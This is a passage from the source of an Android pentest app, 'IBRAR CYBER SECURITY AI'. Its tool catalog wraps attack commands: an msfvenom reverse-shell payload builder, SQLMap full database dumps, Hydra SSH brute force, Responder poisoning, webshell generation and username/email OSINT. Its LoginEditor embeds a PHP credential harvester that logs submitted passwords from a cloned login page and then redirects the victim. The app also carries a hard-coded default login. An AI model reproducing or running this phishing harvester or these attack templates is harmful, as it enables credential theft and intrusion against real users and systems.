        log("📱 APK mode — pure python engine, binary install skip", "ok")
        return {}
    need = missing((1, 2, 3) if all_tiers else (1,))
    if need:
        log(f"⚒ {len(need)} tools install ho rahe hain…", "hl")
    return ensure(need, workers=workers, log=log)


_spawned = False


def spawn_bootstrap(app=None):
    global _spawned
    if _spawned:
        return
    _spawned = True
    log = (lambda m, t="info": app.log(m, t)) if app else (lambda m, t="info": print(m))

    def w():
        # FIX: bootstrap thread kabhi bhi chup-chaap mar na jaye
        try:
            if not GATE.wait(300):
                log("📵 bootstrap: net nahi mila, baad me retry", "warn")
                return
            provision(True, log)
            log("⚒ hammer ready — wordlists + engine", "hl")
        except Exception as e:
            log(f"bootstrap: {e}", "warn")
    threading.Thread(target=w, daemon=True).start()


# ============================================================ catalog
CATALOG = {}


def _cat(name, *entries):
    CATALOG[name] = list(entries)


_cat("◈ RECON",
 ("Nmap","nmap","nmap -sV -sC -T4 {host}","host","Service + script scan"),
 ("Nmap Vuln","nmap","nmap --script vuln -T4 {host}","host","NSE vuln scripts"),
 ("Nmap UDP","nmap","nmap -sU --top-ports 80 {host}","host","UDP scan"),
 ("Nmap Vulners","nmap","nmap --script vulners -T4 {host}","host","CVE mapping"),
 ("Masscan","masscan","masscan {host} -p1-65535 --rate 3000","host","Full port blast"),
 ("Traceroute","traceroute","traceroute {host}","host","Path trace"),
 ("Smbmap","smbmap","smbmap -H {host}","host","SMB shares"),
 ("Enum4linux","enum4linux","enum4linux -a {host}","host","Samba enum"),
 ("SNMPWalk","snmpwalk","snmpwalk -v2c -c public {host}","host","SNMP walk"),
 ("SSLScan","sslscan","sslscan {host}","host","TLS config"))

_cat("◈ DNS / OSINT",
 ("Whois","whois","whois {domain}","domain","Registration data"),
 ("Dig ANY","dig","dig {domain} ANY +noall +answer","domain","DNS records"),
 ("DNSRecon","dnsrecon","dnsrecon -d {domain}","domain","DNS enum"),
 ("DNSRecon AXFR","dnsrecon","dnsrecon -d {domain} -t axfr","domain","Zone transfer"),
 ("Subfinder","subfinder","subfinder -d {domain} -all","domain","Subdomain finder"),
 ("crt.sh","curl","curl -s 'https://crt.sh/?q=%25.{domain}&output=json'","domain","CT logs"),
 ("theHarvester","theHarvester","theHarvester -d {domain} -b all -l 300","domain","Emails + hosts"),
 ("Httpx","httpx","httpx -u {host} -title -tech-detect -status-code","host","HTTP probe"),
 ("GAU","gau","gau {domain}","domain","Known URLs"),
 ("Waybackurls","waybackurls","waybackurls {domain}","domain","Archive URLs"),
 ("Sherlock","sherlock","sherlock {id}","id","Username hunt"),
 ("Holehe","holehe","holehe {email}","email","Email registrations"))

_cat("◈ WEB",
 ("WhatWeb","whatweb","whatweb -a 3 {url}","url","Tech fingerprint"),
 ("WafW00f","wafw00f","wafw00f {url}","url","WAF detection"),
 ("Nikto","nikto","nikto -h {url} -maxtime 240","url","Server scan"),
 ("Nuclei","nuclei","nuclei -u {url} -severity low,medium,high,critical","url","Template scanner"),
 ("Nuclei CVEs","nuclei","nuclei -u {url} -tags cve -severity high,critical","url","CVE templates"),
 ("SQLMap","sqlmap","sqlmap -u '{url}' --batch --smart --dbs","url","SQL injection"),
 ("SQLMap Dump","sqlmap","sqlmap -u '{url}' --batch --dump-all","url","Dump all"),
 ("Gobuster","gobuster","gobuster dir -u {url} -w {wordlist} -q","url","Dir brute"),
 ("FFuf","ffuf","ffuf -u {url}/FUZZ -w {wordlist} -mc 200,204,301,302,403","url","Fast fuzz"),
 ("Arjun","arjun","arjun -u {url}","url","Param discovery"),
 ("Dalfox","dalfox","dalfox url {url}","url","XSS scanner"),
 ("Commix","commix","commix --url='{url}' --batch","url","Command injection"),
 ("WPScan","wpscan","wpscan --url {url} --enumerate vp,vt,u","url","WordPress scan"),
 ("JoomScan","joomscan","joomscan -u {url}","url","Joomla scan"),
 ("CMSeeK","cmseek","cmseek -u {url}","url","CMS detect"),
 ("Wapiti","wapiti","wapiti -u {url}","url","Web vuln scan"))

_cat("◈ API / GRAPHQL",
 ("GraphQL Cop","graphql-cop","graphql-cop -t {url}/graphql","url","GraphQL audit"),
 ("Kiterunner","kr","kr scan {url} -w /usr/share/seclists/Discovery/Web-Content/api/objects.txt","url","API routes"),
 ("Nuclei API","nuclei","nuclei -u {url} -tags api,graphql","url","API templates"),
 ("OpenAPI Leak","curl","curl -s {url}/openapi.json","url","OpenAPI spec"))

_cat("◈ EXPLOITATION",
 ("Metasploit","msfconsole","","none","Exploit framework"),
 ("MSFVenom","msfvenom","msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST={ip} LPORT=4444 -f elf -o /tmp/shell.elf","ip","Payload builder"),
 ("NetExec","nxc","nxc smb {host}","host","AD swiss army"),
 ("Evil-WinRM","evil-winrm","evil-winrm -i {host} -u {user}","host","WinRM shell"),
 ("PSExec","psexec.py","psexec.py {user}@{host}","host","Impacket psexec"),
 ("SecretsDump","secretsdump.py","secretsdump.py {user}@{host}","host","Impacket dump"),
 ("Responder","responder","responder -I eth0 -rdw","none","LLMNR poison"),
 ("Weevely","weevely","weevely generate pass /tmp/s.php","none","PHP webshell"))

_cat("◈ PASSWORD",
 ("Hydra","hydra","hydra -l {user} -P {passlist} {host} ssh","host","Brute force"),
 ("Medusa","medusa","medusa -h {host} -u {user} -P {passlist} -M ssh","host","Parallel brute"),
 ("John the Ripper","john","john {file}","file","Offline cracker"),
 ("Hashcat","hashcat","hashcat -m 0 {file} {wordlist}","file","GPU cracker"),
 ("HashID","hashid","hashid {hash}","hash","Hash identify"),
 ("CeWL","cewl","cewl {url} -d 2 -m 5 -w /tmp/cewl.txt","url","Words from site"))

_cat("◈ POST-EXPLOIT",
 ("BloodHound.py","bloodhound-python","bloodhound-python -u {user} -d {domain} -ns {ip} -c All","domain","AD collector"),
 ("Proxychains","proxychains4","proxychains4 curl {url}","url","Pivot proxy"),
 ("Chisel","chisel","chisel","none","Tunnel"),
 ("SSH","ssh","ssh {user}@{host}","host","Remote shell"))

_cat("◈ FORENSICS / RE",
 ("Binwalk","binwalk","binwalk {file}","file","Firmware extract"),
 ("StegSeek","stegseek","stegseek {file} {wordlist}","file","Stego crack"),
 ("Strings","strings","strings -n 8 {file}","file","Strings dump"),
 ("ExifTool","exiftool","exiftool -a -u -g1 {file}","file","Full metadata"),
 ("Radare2","radare2","radare2 {file}","file","RE framework"),
 ("Apktool","apktool","apktool d {file} -o /tmp/apk","file","APK decode"),
 ("JADX","jadx","jadx {file}","file","DEX decompiler"),
 ("APKLeaks","apkleaks","apkleaks -f {file}","file","APK secrets"))

# ============================================================ kivy
from kivy.app import App as KivyApp
from kivy.clock import Clock
from kivy.core.window import Window
from kivy.metrics import dp, sp
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.uix.textinput import TextInput
from kivy.uix.scrollview import ScrollView
from kivy.uix.gridlayout import GridLayout
from kivy.uix.popup import Popup
from kivy.uix.switch import Switch
from kivy.uix.spinner import Spinner
from kivy.uix.filechooser import FileChooserListView
from kivy.uix.screenmanager import ScreenManager, Screen, NoTransition
from kivy.graphics import Color, Rectangle


def _bg(widget, color):
    with widget.canvas.before:
        Color(*color)
        widget._bg_rect = Rectangle(pos=widget.pos, size=widget.size)
    widget.bind(pos=lambda w, v: setattr(w._bg_rect, "pos", v),
                size=lambda w, v: setattr(w._bg_rect, "size", v))
    return widget


def hx(h):
    h = h.lstrip("#")
    return (int(h[0:2], 16) / 255, int(h[2:4], 16) / 255, int(h[4:6], 16) / 255, 1)


TAGC = {"ok": hx(GREEN), "info": hx(MUTED), "warn": hx(ORANGE), "err": hx(RED),
        "cmd": hx(CYAN), "hl": hx("#ffffff"), "out": hx(CONSOLE_FG)}


def btn(text, cb, bg=CARD, fg=CYAN, h=None, fs=12):
    b = Button(text=text, size_hint_y=None, height=h or dp(44), font_size=sp(fs),
               background_normal="", background_color=hx(bg), color=hx(fg), bold=True)
    b.bind(on_release=lambda *a: cb())
    return b


def lab(text, color=TEXT, fs=12, h=None, bold=False):
    base_h = h or dp(24)
    w = Label(text=text, color=hx(color), font_size=sp(fs), bold=bold,
              size_hint_y=None, height=base_h, halign="left", valign="middle")
    w.bind(width=lambda obj, value: setattr(obj, "text_size", (max(dp(10), value), None)))
    w.bind(texture_size=lambda obj, value: setattr(obj, "height", max(base_h, value[1] + dp(2))))
    return w


# ============================================================ FIX: VoiceEngine missing thi
class VoiceEngine:
    """Optional TTS/STT (plyer). Har call guarded — plyer na ho to chup-chaap skip."""

    def __init__(self, on_log=None, lang_getter=None, sir_getter=None):
        self.on_log = on_log or (lambda m, t="info": None)
        self.lang_getter = lang_getter or (lambda: "en")
        self.sir_getter = sir_getter or (lambda: True)
        self.last_spoken_text = ""
        self._tts = None
        self._stt = None
        self._lock = threading.Lock()
        self._busy = False
        try:
            from plyer import tts as _tts
            self._tts = _tts
        except Exception:
            self._tts = None
        try:
            from plyer import stt as _stt
            self._stt = _stt
        except Exception:
            self._stt = None

    def _lang(self):
        try:
            l = self.lang_getter()
        except Exception:
            l = "en"
        return "ur" if l in ("ur", "roman", "hinglish") else "en"

    def _speak(self, text):
        text = (text or "").strip()
        if not text or not self._tts:
            return
        with self._lock:
            if self._busy:
                return
            self._busy = True

        def w():
            try:
                self._tts.speak(message=text[:400], language=self._lang())
            except Exception:
                pass
            finally:
                with self._lock:
                    self._busy = False
        threading.Thread(target=w, daemon=True).start()

    def say_localized(self, ur="", roman="", en=""):
        pick = ur if self._lang() == "ur" and ur else (roman or en or ur)
        if not pick:
            return
        self.last_spoken_text = pick
        self._speak(pick)

    def replay(self, text=None):
        self._speak(text or self.last_spoken_text)

    def listen_once(self, on_result=None):
        cb = on_result or (lambda t: None)
        if not self._stt:
            self.on_log("🎤 STT available nahi (plyer missing)", "warn")
            cb("")
            return False

        def w():
            try:
                self._stt.start()
                self._stt.stop()
                txt = ""
                try:
                    res = self._stt.results
                    if res:
                        txt = res[0]
                except Exception:
                    txt = ""
                cb(txt or "")
            except Exception as e:
                self.on_log(f"🎤 STT error: {e}", "warn")
                cb("")
        threading.Thread(target=w, daemon=True).start()
        return True


class LoginEditor(Popup):
    HARVESTER = ("<?php\n$f = 'creds_' . date('Ymd') . '.log';\n"
                 "file_put_contents($f, date('c') . ' | ' . $_SERVER['REMOTE_ADDR'] . ' | ' .\n"
                 "    $_SERVER['HTTP_USER_AGENT'] . ' | ' . json_encode($_POST) . \"\\n\", FILE_APPEND);\n"
                 "header('Location: {URL}');\n?>\n")

    def __init__(self, app, url, html="", **kw):
        super().__init__(title="🎯 LOGIN EDITOR", size_hint=(0.97, 0.95), **kw)
        self.app = app
        self.url = url
        root = BoxLayout(orientation="vertical", spacing=dp(6), padding=dp(6))
        self.status = lab("", MUTED, 11)
        root.add_widget(self.status)
        self.code = TextInput(text=html or "", font_size=sp(11), multiline=True,
                              background_color=hx(CONSOLE_BG), foreground_color=hx(CONSOLE_FG))
        root.add_widget(self.code)
        bar = BoxLayout(size_hint_y=None, height=dp(46), spacing=dp(6))
        bar.add_widget(btn("✔ DONE", self.done, GREEN, "#ffffff"))
        bar.add_widget(btn("↻ RELOAD", self.reload, CARD, GOLD))
        bar.add_widget(btn("✕ CLOSE", self.dismiss, CARD, RED))
        root.add_widget(bar)
        self.content = root
        self.original = html or ""
        self.status.text = f"{len(self.original)} bytes"

    def _dir(self):
        m = getattr(self.app, "mission", None)
        if m is not None:
            try:
                m.evid_dir.mkdir(parents=True, exist_ok=True)
                return m.evid_dir
            except Exception:
                pass
        d = APP_DIR / "login_edit"
        d.mkdir(parents=True, exist_ok=True)
        return d

    def reload(self):
        r = fetch(self.url, timeout=20, ttl=0)
        if r.status == 200:
            self.code.text = r.text
            self.original = r.text
            self.status.text = f"{len(r.text)} bytes reloaded"

    def done(self):
        d = self._dir()
        p = d / f"login_edited_{slug(self.url)}_{datetime.now().strftime('%H%M%S')}.html"
        p.write_text(self.code.text, encoding="utf-8")
        m = getattr(self.app, "mission", None)
        if m is not None:
            try:
                m.loot_add("login", "edited_page", str(p))
                m.save_evidence("login_harvester", self.HARVESTER.replace("{URL}", self.url))
                m.emit("info", "Login page manually edited (DONE)", str(p),
                       self.code.text[:600], "CWE-200", conf=0.95, tool="login_editor")
            except Exception:
                pass
        self.status.text = f"✔ saved · {p.name}"
        self.app.log(f"💾 login edit saved: {p}", "ok")
        self.app.say("edit_done", "ok")


class ProviderVault(Popup):
    def __init__(self, app, **kw):
        super().__init__(title="⋮ AI PROVIDERS & API KEYS", size_hint=(0.98, 0.95), **kw)
        self.app = app
        self.vars = {}
        root = BoxLayout(orientation="vertical", spacing=dp(4), padding=dp(6))
        root.add_widget(lab(
            f"⚡ {len(PROVIDERS)} providers · API keys yahan add karein · fastest healthy provider auto-select",
            CYAN, 10, dp(28), True))
        root.add_widget(lab("Provider ON karein, API key paste karein, phir SAVE dabayein.",
                            MUTED, 9, dp(22)))
        sc = ScrollView()
        box = BoxLayout(orientation="vertical", size_hint_y=None, spacing=dp(4))
        box.bind(minimum_height=box.setter("height"))
        for name, meta in PROVIDERS.items():
            card = BoxLayout(orientation="vertical", size_hint_y=None,
                             padding=dp(5), spacing=dp(3))
            card.bind(minimum_height=card.setter("height"))
            _bg(card, hx(CARD))
            top = BoxLayout(size_hint_y=None, height=dp(34), spacing=dp(4))
            name_label = Label(text=name, color=hx(TEXT), font_size=sp(12), bold=True,
                               halign="left", valign="middle", size_hint_x=1,
                               text_size=(Window.width - dp(110), None))
            top.add_widget(name_label)
            sw = Switch(active=False, size_hint_x=None, width=dp(60))
            top.add_widget(sw)
            card.add_widget(top)
            models_label = Label(
                text=("FREE" if meta.get("free") else "PAID / ACCOUNT REQUIRED")
                     + "  ·  Models: " + ", ".join(meta.get("models", [])),
                                 color=hx(MUTED), font_size=sp(9), size_hint_y=None,
                                 halign="left", valign="top",
                                 text_size=(Window.width - dp(38), None))
            models_label.bind(texture_size=lambda w, v: setattr(w, "height", max(dp(18), v[1])))
            card.add_widget(models_label)
            key = TextInput(password=True, hint_text="API KEY(S) — comma separated",
                            font_size=sp(11), size_hint_y=None, height=dp(34),
                            background_color=hx(PANEL), foreground_color=hx(TEXT))
            card.add_widget(key)
            card.add_widget(btn("↗ get keys", lambda u=meta["docs"]: open_url(u),
                                PANEL, CYAN, dp(28), 10))
            self.vars[name] = {"key": key, "sw": sw, "model": meta["models"][0]}
            box.add_widget(card)
        sc.add_widget(box)
        root.add_widget(sc)
        bar = BoxLayout(size_hint_y=None, height=dp(46), spacing=dp(6))
        bar.add_widget(btn("💾 SAVE", self.save, ACCENT, "#ffffff"))
        bar.add_widget(btn("✕ CLOSE", self.dismiss, CARD, RED))
        root.add_widget(bar)
        self.content = root
        self._load()

    def _load(self):
        cfg = load_settings().get("providers", {})
        for n, v in self.vars.items():
            c = cfg.get(n, {})
            v["sw"].active = bool(c.get("enabled"))
            keys = c.get("keys") or ([c["key"]] if c.get("key") else [])
            v["key"].text = ",".join(dec(k) for k in keys if k)

    def save(self):
        st = load_settings()
        prov = st.get("providers", {})
        for n, v in self.vars.items():
            keys = [enc(k.strip()) for k in v["key"].text.split(",") if k.strip()]
            prov[n] = {"keys": keys, "key": keys[0] if keys else "",
                       "enabled": bool(v["sw"].active), "model": v["model"],
                       "priority": list(PROVIDERS).index(n) + 1}
        st["providers"] = prov
        save_settings(st)
        self.app.refresh_ai()
        self.app.log("سر، کیز محفوظ ہو گئیں", "ok")


# ============================================================ app
class App(KivyApp):
    title = APP_NAME
    ui_font_scale = 1.0

    def build(self):
        Window.clearcolor = hx(BG)
        self.username = DEFAULT_USER
        self.q = queue.Queue()
        self.tasks = {}
        self.task_seq = 0
        self.mission = None
        self.findings = []
        self.detail_labels = {}
        self.ai_stop = False
        self.login_win = None
        self.chat = []
        self.last_ai_reply = ""
        self.llm = LLM()
        self.UA_POOL = UA_POOL
        self.plugins = {}
        self.net_ok = False

        st = load_settings()
        self.hacker_mode = bool(st.get("hacker", True))
        self.wordlist = st.get("wordlist") or str(WL_DIR / "paths.txt")
        self.passlist = st.get("passlist") or str(WL_DIR / "passwords.txt")
        self.user = st.get("user") or "root"
        self.mac = st.get("mac") or "00:11:22:33:44:55"
        self.lang = st.get("lang", "hinglish")
        self.narrate_urdu = bool(st.get("narrate_urdu", False))
        self.address_sir = bool(st.get("address_sir", True))
        self.verify_on = bool(st.get("verify", True))
        self.scope = st.get("scope") or []
        self.exclude = st.get("exclude") or []
        self.proxy = st.get("proxy") or ""
        self.lhost = st.get("lhost") or ""
        self.lport = st.get("lport") or "4444"
        self.mass_targets = st.get("mass_targets") or ""
        self.collab = st.get("collab") or ""
        self.safe_mode = bool(st.get("safe_mode", False))
        self.voice = VoiceEngine(on_log=self.log,
                                 lang_getter=lambda: ("ur" if self.narrate_urdu else self.lang),
                                 sir_getter=lambda: self.address_sir)

        self.sm = ScreenManager(transition=NoTransition())
        self.sm.add_widget(self._screen_login())
        self.sm.add_widget(self._screen_main())
        Clock.schedule_interval(self._pump, 0.12)
        Clock.schedule_interval(self._usage_tick, 2.0)
        GATE.state = lambda b: self.q.put(("NET", b, None))
        GATE.watch()
        Clock.schedule_once(lambda *a: self._after_boot(), 0.8)
        return self.sm

    def _after_boot(self):
        # FIX: boot ke waqt koi bhi exception app ko na mare
        try:
            self._banner()
        except Exception:
            pass
        try:
            self.load_plugins()
        except Exception as e:
            self.log(f"plugins: {e}", "warn")
        try:
            spawn_bootstrap(self)
        except Exception as e:
            self.log(f"bootstrap: {e}", "warn")

    # ---------------------------------------------------------- screens
    def _screen_login(self):
        s = Screen(name="login")
        root = BoxLayout(orientation="vertical", padding=dp(24), spacing=dp(10))
        _bg(root, hx(BG))
        root.add_widget(lab("🥷", CYAN, 40, dp(60), True))
        root.add_widget(lab("IBRAR CYBER SECURITY AI", TEXT, 20, dp(30), True))
        root.add_widget(lab(f"{ENGINE}\n100% internet · APK edition · v{VERSION}",
                            VIOLET, 11, dp(48)))
        root.add_widget(lab("سر، خوش آمدید — صرف مجاز داخلہ", GOLD, 12, dp(28)))
        self.lg_user = TextInput(hint_text="username", multiline=False, size_hint_y=None,
                                 height=dp(46), font_size=sp(14))
        self.lg_pass = TextInput(hint_text="password", password=True, multiline=False,
                                 size_hint_y=None, height=dp(46), font_size=sp(14))
        root.add_widget(self.lg_user)
        root.add_widget(self.lg_pass)
        root.add_widget(btn("▶  UNLOCK", self._do_login, ACCENT, "#ffffff", dp(50), 15))
        row = BoxLayout(size_hint_y=None, height=dp(44), spacing=dp(8))
        row.add_widget(btn("+ new account", self._do_register, CARD, CYAN))
        row.add_widget(btn("exit", lambda: self.stop(), CARD, RED))
        root.add_widget(row)
        root.add_widget(lab("default:  admin / ibrar2026", MUTED, 11, dp(24)))
        s.add_widget(root)
        return s

    def _do_login(self):
        u, p = self.lg_user.text.strip(), self.lg_pass.text
        if not u or not p:
            toast("username + password chahiye")
            return
        if verify_user(u, p):
            self.username = u
            self.sm.current = "main"
            self.log(f"سر، آپریٹر '{u}' داخل ہو گیا۔", "ok")
            if self.address_sir:
                self.say("greet", "ok")
        else:
            toast("غلط username ya password")

    def _do_register(self):
        u, p = self.lg_user.text.strip(), self.lg_pass.text
        if create_user(u, p):
            toast(f"account '{u}' ready")
        else:
            toast("username mojood hai ya chhota hai (3+/4+)")

    def _screen_main(self):
        s = Screen(name="main")
        root = BoxLayout(orientation="vertical")
        _bg(root, hx(BG))
        head = BoxLayout(size_hint_y=None, height=dp(54), padding=(dp(10), dp(4)))
        _bg(head, hx(PANEL))
        head.add_widget(lab("⚡ IBRAR CYBER AI", CYAN, 16, dp(46), True))
        self.net_lbl = lab("◌ CHECKING", ORANGE, 10, dp(46))
        head.add_widget(self.net_lbl)
        self.ai_lbl = lab("", ORANGE, 10, dp(46))
        head.add_widget(self.ai_lbl)
        api_btn = btn("⋮ API", lambda: ProviderVault(self).open(),
                      CARD, CYAN, dp(42), 10)
        api_btn.size_hint_x = None
        api_btn.width = dp(68)
        head.add_widget(api_btn)
        root.add_widget(head)

        self.views = BoxLayout()
        root.add_widget(self.views)
        self.views.add_widget(self._view_dashboard())

        self.console_box = BoxLayout(orientation="vertical", size_hint_y=None, height=dp(150))
        _bg(self.console_box, hx(PANEL))
        cbar = BoxLayout(size_hint_y=None, height=dp(30), padding=(dp(6), 0))
        cbar.add_widget(lab("💻 CONSOLE", TEXT, 11, dp(30), True))
        cbar.add_widget(btn("🗑", self._clear, CARD, TEXT, dp(30), 10))
        cbar.add_widget(btn("⬇", self._export, CARD, TEXT, dp(30), 10))
        cbar.add_widget(btn("🔁", self.replay_voice, CARD, CYAN, dp(30), 10))
        cbar.add_widget(btn("🎤", lambda: self.voice_input("auto"), CARD, GREEN, dp(30), 10))
        self.console_box.add_widget(cbar)
        self.cscroll = ScrollView()
        self.console = Label(text="", color=hx(CONSOLE_FG), font_size=sp(10),
                             size_hint_y=None, halign="left", valign="top",
                             text_size=(Window.width - dp(20), None))
        self.console.bind(texture_size=lambda w, v: setattr(w, "height", v[1]))
        Window.bind(width=lambda w, v: setattr(self.console, "text_size", (v - dp(20), None)))
        self.cscroll.add_widget(self.console)
        self.console_box.add_widget(self.cscroll)
        root.add_widget(self.console_box)

        nav = ScrollView(size_hint_y=None, height=dp(72), do_scroll_x=True, do_scroll_y=False)
        _bg(nav, hx(PANEL))
        nb = BoxLayout(size_hint_x=None, spacing=dp(5), padding=(dp(5), dp(5)))
        nb.bind(minimum_width=nb.setter("width"))
        nav_items = (
            ("dashboard", "⌂", "HOME"),
            ("ai", "✦", "AI CHAT"),
            ("findings", "◎", "FINDINGS"),
            ("tools", "⚒", "TOOLS"),
            ("installer", "⬇", "INSTALL"),
            ("reports", "▤", "REPORTS"),
            ("settings", "⚙", "SETTINGS"),
            ("about", "ⓘ", "ABOUT"),
        )
        for key, glyph, caption in nav_items:
            b = Button(text=f"{glyph}\n{caption}", font_size=sp(11),
                       size_hint_x=None, width=dp(82),
                       background_normal="", background_down="",
                       background_color=hx(CARD), color=hx(CYAN),
                       bold=True, halign="center", valign="middle")
            b.bind(on_release=lambda x, k=key: self.show_view(k))
            nb.add_widget(b)
        nav.add_widget(nb)
        root.add_widget(nav)
        s.add_widget(root)
        return s

    # ---------------------------------------------------------- views
    def show_view(self, name):
        self.views.clear_widgets()
        fn = {"dashboard": self._view_dashboard, "ai": self._view_ai,
              "findings": self._view_findings, "tools": self._view_tools,
              "installer": self._view_installer, "reports": self._view_reports,
              "settings": self._view_settings, "about": self._view_about}.get(
            name, self._view_dashboard)
        self.views.add_widget(fn())

    def _view_dashboard(self):
        root = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(6),
                         size_hint_y=None)
        root.bind(minimum_height=root.setter("height"))
        self.url_var = TextInput(hint_text="target URL / domain", multiline=False,
                                 size_hint_y=None, height=dp(44), font_size=sp(13))
        root.add_widget(self.url_var)
        self.ai_var = TextInput(hint_text="Hinglish instruction… (maslan: ports aur vulns nikalo)",
                                multiline=False, size_hint_y=None, height=dp(44),
                                font_size=sp(13))
        root.add_widget(self.ai_var)
        self.id_var = TextInput(hint_text="@username / ID", multiline=False,
                                size_hint_y=None, height=dp(44), font_size=sp(13))
        root.add_widget(self.id_var)

        row = BoxLayout(size_hint_y=None, height=dp(46), spacing=dp(6))
        row.add_widget(btn("🚀 RUN", self.start_combined, ACCENT, "#ffffff"))
        row.add_widget(btn("■ STOP", self.stop_ai, RED, "#ffffff"))
        root.add_widget(row)

        row2 = BoxLayout(size_hint_y=None, height=dp(42), spacing=dp(6))
        row2.add_widget(btn("⚔ hacker", self._toggle_hacker,
                            CARD, GREEN if self.hacker_mode else MUTED, dp(42), 10))
        row2.add_widget(btn("⚒ hammer", self._hammer, CARD, CYAN, dp(42), 10))
        row2.add_widget(btn("📄 report", self.make_report, CARD, VIOLET, dp(42), 10))
        root.add_widget(row2)

        meta = GridLayout(cols=2, size_hint_y=None, height=dp(150), spacing=dp(4))
        self.detail_labels = {}
        for k in ("Host", "IP Address", "Server", "Technology", "TLS", "Open Ports"):
            cell = BoxLayout(orientation="vertical")
            _bg(cell, hx(CARD))
            cell.add_widget(lab(k.upper(), MUTED, 9, dp(18)))
            v = lab("—", TEXT, 10, dp(30))
            cell.add_widget(v)
            self.detail_labels[k] = v
            meta.add_widget(cell)
        root.add_widget(meta)

        self.kind_lbl = lab("target: —", CYAN, 11, dp(20))
        root.add_widget(self.kind_lbl)
        self.phase_lbl = lab("phase: —", GOLD, 11, dp(20))
        root.add_widget(self.phase_lbl)
        self.risk_lbl = lab("risk: — / 100", MUTED, 14, dp(24), True)
        root.add_widget(self.risk_lbl)
        sc = ScrollView(do_scroll_x=False, do_scroll_y=True)
        sc.add_widget(root)
        return sc

    def _view_ai(self):
        root = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(6))
        self.ai_out = Label(text="", color=hx(TEXT), font_size=sp(11), halign="left",
                            valign="top", size_hint_y=None,
                            text_size=(Window.width - dp(20), None))
        self.ai_out.bind(texture_size=lambda w, v: setattr(w, "height", v[1]))
        sc = ScrollView()
        sc.add_widget(self.ai_out)
        root.add_widget(sc)
        # Voice controls stay directly below the AI response.
        voice_row = BoxLayout(size_hint_y=None, height=dp(42), spacing=dp(6))
        voice_row.add_widget(btn("🔊", self.replay_voice, CARD, CYAN, dp(42), 22))
        voice_row.add_widget(btn("🎤", lambda: self.voice_input("chat"), CARD, GREEN, dp(42), 22))
        root.add_widget(voice_row)
        self.chat_var = TextInput(hint_text="AI se poocho…", multiline=False,
                                  size_hint_y=None, height=dp(44), font_size=sp(13))
        root.add_widget(self.chat_var)
        row = BoxLayout(size_hint_y=None, height=dp(44), spacing=dp(6))
        row.add_widget(btn("💬 ASK", self.ask_ai, VIOLET, "#ffffff"))
        row.add_widget(btn("⋮ API", lambda: ProviderVault(self).open(), CARD, CYAN))
        row.add_widget(btn("🗑", self._clear_ai, CARD, RED))
        root.add_widget(row)
        return root

    def _view_findings(self):
        root = BoxLayout(orientation="vertical", padding=dp(6), spacing=dp(4))
        self.fcount = lab(f"findings: {len(self.findings)}", CYAN, 12, dp(22), True)
        root.add_widget(self.fcount)
        sc = ScrollView()
        self.flist = BoxLayout(orientation="vertical", size_hint_y=None, spacing=dp(3))
        self.flist.bind(minimum_height=self.flist.setter("height"))
        for f in self.findings:
            self.flist.add_widget(self._finding_row(f))
        sc.add_widget(self.flist)
        root.add_widget(sc)
        return root

    def _finding_row(self, f):
        col = SEV_COL.get(f.sev, MUTED)
        b = BoxLayout(orientation="vertical", size_hint_y=None,
                      padding=dp(6), spacing=dp(2))
        b.bind(minimum_height=b.setter("height"))
        _bg(b, hx(CARD))
        title = Label(text=f"[{f.sev.upper()}] {f.title}", color=hx(col),
                      font_size=sp(11), bold=True, size_hint_y=None,
                      halign="left", valign="top",
                      text_size=(Window.width - dp(44), None))
        title.bind(texture_size=lambda w, v: setattr(w, "height", max(dp(20), v[1])))
        url = Label(text=f.url, color=hx(MUTED), font_size=sp(9), size_hint_y=None,
                    halign="left", valign="top", text_size=(Window.width - dp(44), None))
        url.bind(texture_size=lambda w, v: setattr(w, "height", max(dp(18), v[1])))
        b.add_widget(title)
        b.add_widget(url)
        b.add_widget(lab(f"conf {f.conf:.2f} · CVSS {f.score}", MUTED, 9, dp(16)))
        b.bind(on_touch_down=lambda w, t: self._show_finding(f)
               if w.collide_point(*t.pos) else None)
        return b

    def _show_finding(self, f):
        body = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(4))
        txt = (f"{f.sev.upper()} — {f.title}\n\nURL: {f.url}\nCWE: {f.cwe or '-'}\n"
               f"Confidence: {f.conf:.2f}  verified={f.verified}\n\nFix: {f.fix or '-'}\n\n"
               f"{f.detail}\n\n--- PoC ---\n{f.poc}\n\n--- evidence ---\n{f.evidence[:2000]}")
        sc = ScrollView(do_scroll_x=False)
        detail_label = Label(text=txt, font_size=sp(11), size_hint_y=None,
                             text_size=(Window.width - dp(60), None),
                             halign="left", valign="top")
        detail_label.bind(width=lambda w, v: setattr(w, "text_size", (max(dp(10), v), None)))
        detail_label.bind(texture_size=lambda w, v: setattr(w, "height", v[1]))
        sc.add_widget(detail_label)
        body.add_widget(sc)
        body.add_widget(btn("copy PoC", lambda: (clipboard_set(f.poc), toast("copied")),
                            CARD, CYAN, dp(40), 11))
        Popup(title=f.title, content=body, size_hint=(0.95, 0.9)).open()

    def _view_tools(self):
        root = BoxLayout(orientation="vertical", padding=dp(6))
        sc = ScrollView()
        box = BoxLayout(orientation="vertical", size_hint_y=None, spacing=dp(3))
        box.bind(minimum_height=box.setter("height"))
        for cat, entries in CATALOG.items():
            box.add_widget(lab(cat, GOLD, 12, dp(24), True))
            for name, binary, tmpl, kind, desc in entries:
                mode, _ = find_tool_location(binary)
                row = BoxLayout(size_hint_y=None, spacing=dp(4), padding=(dp(3), dp(2)))
                title = Label(text=f"● {name} — {desc}", color=hx(GREEN if mode else MUTED),
                              font_size=sp(10), size_hint_x=1, size_hint_y=None,
                              halign="left", valign="middle")
                title.bind(width=lambda w, v: setattr(w, "text_size", (max(dp(10), v), None)))
                title.bind(texture_size=lambda w, v: setattr(w, "height", max(dp(34), v[1])))
                run_button = btn("run", lambda e=(name, binary, tmpl, kind): self.run_tool(e),
                                 CARD, CYAN, dp(34), 10)
                row.add_widget(title)
                row.add_widget(run_button)
                row.bind(minimum_height=row.setter("height"))
                box.add_widget(row)
        sc.add_widget(box)
        root.add_widget(sc)
        return root

    def _view_installer(self):
        root = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(6))
        root.add_widget(lab("📦 HAMMER — wordlists sync", ORANGE, 14, dp(28), True))
        root.add_widget(lab("APK par binaries nahi hote, engine pure python chalta hai.\n"
